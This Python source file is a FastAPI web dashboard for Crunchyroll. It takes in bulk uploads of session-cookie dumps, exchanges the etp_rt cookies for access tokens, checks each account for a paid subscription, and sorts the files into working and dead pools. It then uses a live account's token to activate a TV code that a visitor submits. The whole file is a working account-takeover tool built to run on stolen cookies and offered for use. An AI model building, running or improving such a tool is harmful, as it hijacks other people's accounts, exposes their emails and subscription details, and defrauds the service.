#!/usr/bin/env python3
"""
Crunchyroll TV Engine & Web Dashboard (Railway Ready - Zero EOFError)
- Zero-Scan Cookie Upload (ZIP / TXT / JSON / LCE)
- Live Scan on TV Activation + Full Step-by-Step Debugger
- Mobile-Friendly Web UI + REST API
"""

import os
import re
import sys
import json
import uuid
import base64
import shutil
import zipfile
import logging
from pathlib import Path
from typing import Tuple, Optional, Dict

for pkg in ("requests", "fastapi", "uvicorn", "python-multipart"):
    try:
        __import__(pkg.replace("-", "_"))
    except ImportError:
        os.system(f"{sys.executable} -m pip install {pkg} -q")

import requests
import uvicorn
from fastapi import FastAPI, UploadFile, File, Form
from fastapi.responses import HTMLResponse, JSONResponse

requests.packages.urllib3.disable_warnings()

# ==============================================================================
# CONFIGURATION & DEBUGGING SETUP
# ==============================================================================
DEBUG = True

BASE_DIR = Path(__file__).resolve().parent
SAVED_COOKIES_DIR = BASE_DIR / "saved_cookies"
WORKING_COOKIES_DIR = BASE_DIR / "working_cookies"
DEAD_COOKIES_DIR = BASE_DIR / "dead_cookies"

for d in (SAVED_COOKIES_DIR, WORKING_COOKIES_DIR, DEAD_COOKIES_DIR):
    d.mkdir(parents=True, exist_ok=True)

LOG_FILE = BASE_DIR / "debug_tv.log"
logging.basicConfig(
    level=logging.DEBUG if DEBUG else logging.INFO,
    format="%(asctime)s [%(levelname)s] %(message)s",
    handlers=[
        logging.StreamHandler(sys.stdout),
        logging.FileHandler(LOG_FILE, encoding="utf-8")
    ]
)
log = logging.getLogger("CrunchyTV")

TOKEN_URL = "https://beta-api.crunchyroll.com/auth/v1/token"
ME_URL = "https://beta-api.crunchyroll.com/accounts/v1/me"
SUBS_V4_URL = "https://beta-api.crunchyroll.com/subs/v4/accounts/{account_id}/subscriptions"
SUBS_3P_URL = "https://beta-api.crunchyroll.com/subs/v1/subscriptions/{external_id}/third_party_products"
TV_ACTIVATE_URL = "https://www.crunchyroll.com/auth/v1/device"
BASIC_AUTH = "Basic bm9haWhkZXZtXzZpeWcwYThsMHE6"

SESSION = requests.Session()
ADAPTER = requests.adapters.HTTPAdapter(pool_connections=20, pool_maxsize=20, max_retries=0)
SESSION.mount("https://", ADAPTER)


# ==============================================================================
# 1. SMART COOKIE PARSER
# ==============================================================================
def parse_cookies_smart(content: str, filename: str = "") -> Dict[str, str]:
    cookies = {}
    for line in content.splitlines():
        line = line.strip()
        if not line or line.startswith(("#", "//")):
            if line.startswith("#HttpOnly_"):
                line = line[10:]
            else:
                continue
        parts = line.split("\t")
        if len(parts) >= 7 and parts[5].strip():
            cookies[parts[5].strip()] = parts[6].strip()
        elif len(parts) >= 2 and parts[0].strip():
            cookies[parts[0].strip()] = parts[1].strip()
        elif "=" in line and not line.startswith("{"):
            for pair in line.split(";"):
                if "=" in pair:
                    k, _, v = pair.strip().partition("=")
                    if k.strip() and v.strip():
                        cookies[k.strip()] = v.strip()

    if "etp_rt" not in cookies:
        for pat in [
            r'etp_rt[=\s]+([a-f0-9-]{36})',
            r'etp_rt["\']?\s*:\s*["\']([^"\']+)',
            r'rt_id["\']?\s*:\s*["\']([^"\']+)',
        ]:
            m = re.search(pat, content, re.IGNORECASE)
            if m and len(m.group(1).strip()) >= 20:
                cookies["etp_rt"] = m.group(1).strip()
                break

    jwt_match = re.search(r'etp_jwt[=\s":]+(eyJ[^\s;"\']+)', content)
    if jwt_match:
        jwt_val = jwt_match.group(1).strip()
        try:
            payload = jwt_val.split(".")[1]
            payload += "=" * (4 - len(payload) % 4)
            data = json.loads(base64.b64decode(payload))
            if data.get("rt_id") and "etp_rt" not in cookies:
                cookies["etp_rt"] = data["rt_id"]
            if data.get("device_id") and "device_id" not in cookies:
                cookies["device_id"] = data["device_id"]
        except Exception:
            pass

    uuid_pat = r'\b([a-f0-9]{8}-[a-f0-9]{4}-[a-f0-9]{4}-[a-f0-9]{4}-[a-f0-9]{12})\b'
    if "etp_rt" not in cookies and filename:
        m = re.search(uuid_pat, filename, re.IGNORECASE)
        if m:
            cookies["etp_rt"] = m.group(1)
    if "etp_rt" not in cookies:
        matches = re.findall(uuid_pat, content, re.IGNORECASE)
        if matches:
            cookies["etp_rt"] = matches[0]

    return cookies


# ==============================================================================
# 2. ZERO-SCAN UPLOAD HANDLER
# ==============================================================================
def save_uploaded_bytes(filename: str, raw_bytes: bytes) -> Dict[str, int]:
    saved_count = 0
    skipped_count = 0
    valid_exts = (".txt", ".lce", ".json")

    def _store_single(name: str, raw_text: str):
        nonlocal saved_count, skipped_count
        parsed = parse_cookies_smart(raw_text, name)
        etp = parsed.get("etp_rt")
        if not etp:
            skipped_count += 1
            return

        short_id = etp[:12]
        for existing in SAVED_COOKIES_DIR.glob("*.txt"):
            if short_id in existing.name:
                skipped_count += 1
                return

        clean_name = re.sub(r'[<>:"/\\|?*\x00-\x1f]', "_", Path(name).stem)
        dest = SAVED_COOKIES_DIR / f"{clean_name}_{short_id}.txt"
        dest.write_text(raw_text, encoding="utf-8")
        saved_count += 1

    if filename.lower().endswith(".zip"):
        import io
        with zipfile.ZipFile(io.BytesIO(raw_bytes), "r") as zf:
            for member in zf.namelist():
                if member.lower().endswith(valid_exts) and not member.startswith("__MACOSX"):
                    content = zf.read(member).decode("utf-8", errors="ignore")
                    _store_single(os.path.basename(member), content)
    else:
        content = raw_bytes.decode("utf-8", errors="ignore")
        _store_single(filename, content)

    log.info(f"[UPLOAD] File: {filename} | Saved: {saved_count} | Skipped: {skipped_count}")
    return {
        "saved": saved_count,
        "skipped": skipped_count,
        "total_pool": len(list(SAVED_COOKIES_DIR.glob("*.txt"))),
        "working_pool": len(list(WORKING_COOKIES_DIR.glob("*.txt"))),
    }


# ==============================================================================
# 3. LIVE CHECKER & TV ACTIVATOR WITH DEBUGGER
# ==============================================================================
def check_single_cookie_live(file_path: Path) -> Tuple[bool, Optional[Dict], str]:
    filename = file_path.name
    content = file_path.read_text(encoding="utf-8", errors="ignore")
    jar = parse_cookies_smart(content, filename)
    etp = jar.get("etp_rt")

    if not etp:
        return False, None, "NO_ETP_RT"

    dev_id = jar.get("device_id") or str(uuid.uuid4())
    ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:128.0) Gecko/20100101 Firefox/128.0"

    headers = {
        "User-Agent": ua,
        "Accept": "application/json, text/plain, */*",
        "Authorization": BASIC_AUTH,
        "Etp-Anonymous-Id": dev_id,
        "Origin": "https://www.crunchyroll.com",
        "Referer": "https://www.crunchyroll.com/",
        "Content-Type": "application/x-www-form-urlencoded",
    }
    data = f"device_id={dev_id}&device_type=Firefox%20on%20Windows&grant_type=etp_rt_cookie"
    slim_cookies = {"etp_rt": etp}
    if "device_id" in jar:
        slim_cookies["device_id"] = jar["device_id"]

    try:
        r_tok = SESSION.post(TOKEN_URL, headers=headers, data=data, cookies=slim_cookies, timeout=10)
        if r_tok.status_code != 200:
            log.debug(f"[CHECK:{filename}] Token HTTP {r_tok.status_code}: {r_tok.text[:150]}")
            return False, None, f"TOKEN_HTTP_{r_tok.status_code}"

        tok_json = r_tok.json()
        access_token = tok_json.get("access_token")
        account_id = tok_json.get("account_id")
        if not access_token or not account_id:
            return False, None, "NO_ACCESS_TOKEN"

        auth_headers = {"Authorization": f"Bearer {access_token}", "User-Agent": ua, "Accept": "application/json"}
        r_me = SESSION.get(ME_URL, headers=auth_headers, timeout=10)
        if r_me.status_code != 200:
            return False, None, f"ME_HTTP_{r_me.status_code}"

        me = r_me.json()
        email = me.get("email", "unknown")
        ext_id = me.get("external_id", "")

        # Check v4 subscriptions
        r_sub = SESSION.get(SUBS_V4_URL.format(account_id=account_id), headers=auth_headers, timeout=12)
        if r_sub.status_code == 200:
            subs = r_sub.json().get("subscriptions") or []
            if subs:
                cur = next((s for s in subs if s.get("current")), subs[0])
                plan = cur.get("plan") or {}
                nxt = cur.get("nextRenewalDate") or ""
                expiry = nxt.split("T")[0] if nxt else "N/A"
                if not cur.get("onHold") and not plan.get("onHold"):
                    tier = plan.get("tier") or {}
                    plan_name = tier.get("text") or tier.get("value") or "Premium"
                    return True, {
                        "email": email,
                        "plan": plan_name,
                        "expiry": expiry,
                        "access_token": access_token,
                        "device_id": dev_id,
                    }, "VALID_V4"

        # Check 3rd-party channel subscriptions
        if ext_id:
            r_3p = SESSION.get(SUBS_3P_URL.format(external_id=ext_id), headers=auth_headers, timeout=10)
            if r_3p.status_code == 200:
                items = r_3p.json().get("items") or []
                if items:
                    item = items[0]
                    prod = item.get("product") or {}
                    plan_name = prod.get("name") or item.get("name") or "Channel Sub"
                    expiry = (item.get("expiration_date") or "")[:10] or "N/A"
                    return True, {
                        "email": email,
                        "plan": plan_name,
                        "expiry": expiry,
                        "access_token": access_token,
                        "device_id": dev_id,
                    }, "VALID_3P"

        return False, None, f"FREE_ACCOUNT ({email})"

    except Exception as e:
        log.error(f"[CHECK:{filename}] Exception: {e}")
        return False, None, f"EXCEPTION: {str(e)[:40]}"


def activate_tv_code(access_token: str, user_code: str, device_id: str = None) -> Tuple[bool, str, Dict]:
    clean_code = re.sub(r'[^A-Z0-9]', '', user_code.strip().upper())
    anon_id = device_id or str(uuid.uuid4())

    debug_info = {
        "input_code": user_code,
        "clean_code": clean_code,
        "endpoint": TV_ACTIVATE_URL,
        "anon_id": anon_id,
        "status_code": None,
        "response_body": None,
        "error": None,
    }

    if len(clean_code) < 5:
        debug_info["error"] = "Invalid code length"
        return False, "TV Code galat format mein hai (e.g. ABCD12).", debug_info

    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:128.0) Gecko/20100101 Firefox/128.0",
        "Accept": "application/json, text/plain, */*",
        "Authorization": f"Bearer {access_token}",
        "Content-Type": "application/json",
        "Origin": "https://www.crunchyroll.com",
        "Referer": "https://www.crunchyroll.com/activate",
        "ETP-Anonymous-Id": anon_id,
    }

    try:
        resp = SESSION.post(TV_ACTIVATE_URL, headers=headers, json={"user_code": clean_code}, timeout=15)
        debug_info["status_code"] = resp.status_code
        debug_info["response_body"] = resp.text[:400]
        log.debug(f"[TV-DEBUG] Code: {clean_code} | HTTP {resp.status_code} | Body: {resp.text[:250]}")

        if resp.status_code in (200, 204):
            return True, f"TV Activated! Code: {clean_code}", debug_info

        err_msg = f"HTTP {resp.status_code}"
        try:
            ej = resp.json()
            c = ej.get("code") or ej.get("error") or ej.get("message")
            if c:
                err_msg = f"{err_msg} ({c})"
        except Exception:
            pass
        debug_info["error"] = err_msg
        return False, f"TV Activation Failed: {err_msg}", debug_info

    except Exception as e:
        debug_info["error"] = str(e)
        log.exception(f"[TV-DEBUG] Request crash: {e}")
        return False, f"Network Error: {str(e)[:60]}", debug_info


def activate_tv_from_pool(user_code: str) -> Dict:
    # Pehle working_cookies check karein, phir saved_cookies
    pool_files = sorted(WORKING_COOKIES_DIR.glob("*.txt")) + sorted(SAVED_COOKIES_DIR.glob("*.txt"))
    log.info(f"[TV-POOL] Activating '{user_code}' | Available files: {len(pool_files)}")

    if not pool_files:
        return {
            "success": False,
            "message": "Cookie pool khaali hai! Pehle cookies upload karein.",
            "scanned": 0,
            "debug": {"error": "No cookies in pool"}
        }

    scanned = 0
    for fp in pool_files:
        scanned += 1
        is_valid, acc_info, reason = check_single_cookie_live(fp)

        if not is_valid:
            log.info(f"[TV-POOL] [{scanned}] {fp.name} -> {reason} (Moving to dead_cookies)")
            shutil.move(str(fp), str(DEAD_COOKIES_DIR / fp.name))
            continue

        # Valid account -> move to working_cookies if it was in saved_cookies
        if fp.parent == SAVED_COOKIES_DIR:
            dest = WORKING_COOKIES_DIR / fp.name
            shutil.move(str(fp), str(dest))

        tv_ok, tv_msg, tv_debug = activate_tv_code(
            access_token=acc_info["access_token"],
            user_code=user_code,
            device_id=acc_info.get("device_id")
        )

        if tv_ok:
            return {
                "success": True,
                "message": f"TV Activated! Account: {acc_info['email']} ({acc_info['plan']}) | Exp: {acc_info['expiry']}",
                "account": {k: v for k, v in acc_info.items() if k != "access_token"},
                "scanned": scanned,
                "debug": tv_debug
            }

        if tv_debug.get("status_code") in (400, 404):
            return {
                "success": False,
                "message": f"TV Code invalid ya expire ho gaya hai ({tv_debug.get('error')})",
                "scanned": scanned,
                "debug": tv_debug
            }

    return {
        "success": False,
        "message": f"Saari {scanned} cookies check ho gayin, koi active paid account nahi mila.",
        "scanned": scanned,
        "debug": {"error": "All cookies exhausted"}
    }


# ==============================================================================
# 4. WEB DASHBOARD & API (Non-Interactive Railway Server)
# ==============================================================================
app = FastAPI(title="Crunchyroll TV Engine")

HTML_UI = """
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Crunchyroll TV Activator</title>
<style>
  body { font-family: system-ui, sans-serif; background: #0f1117; color: #e2e8f0; margin: 0; padding: 16px; }
  .wrap { max-width: 480px; margin: 0 auto; }
  .card { background: #1a1d27; border: 1px solid #2d3244; border-radius: 12px; padding: 16px; margin-bottom: 14px; }
  h2 { margin: 0 0 12px; font-size: 18px; color: #f97316; }
  .stats { display: flex; gap: 10px; margin-bottom: 12px; }
  .stat { flex: 1; background: #12141c; padding: 10px; border-radius: 8px; text-align: center; }
  .stat b { display: block; font-size: 20px; color: #38bdf8; }
  input[type="text"], input[type="file"] { width: 100%; box-sizing: border-box; padding: 12px; border-radius: 8px; border: 1px solid #334155; background: #0f1117; color: #fff; margin-bottom: 10px; font-size: 15px; }
  button { width: 100%; padding: 12px; border: none; border-radius: 8px; background: #f97316; color: #fff; font-weight: 600; font-size: 15px; cursor: pointer; }
  button:disabled { opacity: 0.5; }
  pre { background: #090b10; padding: 10px; border-radius: 8px; font-size: 12px; overflow-x: auto; color: #94a3b8; white-space: pre-wrap; }
</style>
</head>
<body>
<div class="wrap">
  <div class="card">
    <h2>Crunchyroll TV Pool & Activator</h2>
    <div class="stats">
      <div class="stat"><b id="poolCount">0</b>Unchecked Pool</div>
      <div class="stat"><b id="workCount">0</b>Verified Live</div>
    </div>
    <form id="uploadForm">
      <input type="file" id="cookieFile" accept=".txt,.zip,.json,.lce" required>
      <button type="submit">Upload Cookies (Zero-Scan Save)</button>
    </form>
  </div>

  <div class="card">
    <h2>Activate TV Code</h2>
    <input type="text" id="tvCode" placeholder="Enter 6-digit TV Code (e.g. ABCD12)" maxlength="10">
    <button id="tvBtn" onclick="activateTV()">Scan Live & Activate TV</button>
  </div>

  <div class="card">
    <h2>Status & Debug Log</h2>
    <pre id="output">Ready...</pre>
  </div>
</div>

<script>
async function refreshStats() {
  const r = await fetch('/api/stats');
  const d = await r.json();
  document.getElementById('poolCount').innerText = d.total_pool;
  document.getElementById('workCount').innerText = d.working_pool;
}

document.getElementById('uploadForm').onsubmit = async (e) => {
  e.preventDefault();
  const f = document.getElementById('cookieFile').files[0];
  if (!f) return;
  const fd = new FormData();
  fd.append('file', f);
  document.getElementById('output').innerText = 'Uploading without scan...';
  const r = await fetch('/api/upload', { method: 'POST', body: fd });
  const d = await r.json();
  document.getElementById('output').innerText = JSON.stringify(d, null, 2);
  refreshStats();
};

async function activateTV() {
  const code = document.getElementById('tvCode').value.trim();
  if (!code) return alert('TV Code enter karein!');
  const btn = document.getElementById('tvBtn');
  btn.disabled = true;
  document.getElementById('output').innerText = 'Scanning live cookies & activating TV...';
  try {
    const r = await fetch('/api/activate', {
      method: 'POST',
      headers: {'Content-Type': 'application/json'},
      body: JSON.stringify({ code })
    });
    const d = await r.json();
    document.getElementById('output').innerText = JSON.stringify(d, null, 2);
  } catch (err) {
    document.getElementById('output').innerText = 'Error: ' + err;
  }
  btn.disabled = false;
  refreshStats();
}
refreshStats();
</script>
</body>
</html>
"""

@app.get("/", response_class=HTMLResponse)
def index():
    return HTML_UI

@app.get("/api/stats")
def api_stats():
    return {
        "total_pool": len(list(SAVED_COOKIES_DIR.glob("*.txt"))),
        "working_pool": len(list(WORKING_COOKIES_DIR.glob("*.txt"))),
        "dead_pool": len(list(DEAD_COOKIES_DIR.glob("*.txt"))),
    }

@app.post("/api/upload")
async def api_upload(file: UploadFile = File(...)):
    raw = await file.read()
    res = save_uploaded_bytes(file.filename, raw)
    return JSONResponse(res)

@app.post("/api/activate")
async def api_activate(payload: dict):
    code = payload.get("code", "")
    res = activate_tv_from_pool(code)
    return JSONResponse(res)

@app.get("/api/debug-logs")
def api_debug_logs():
    if LOG_FILE.exists():
        lines = LOG_FILE.read_text(encoding="utf-8", errors="ignore").splitlines()[-50:]
        return {"logs": lines}
    return {"logs": []}


# ==============================================================================
# 5. ENTRYPOINT (Safe for both Railway & Local Terminal)
# ==============================================================================
if __name__ == "__main__":
    port = int(os.environ.get("PORT", 8080))
    log.info(f"Starting CrunchyrollTV Server on port {port} (Non-interactive Railway Safe)")
    uvicorn.run(app, host="0.0.0.0", port=port)
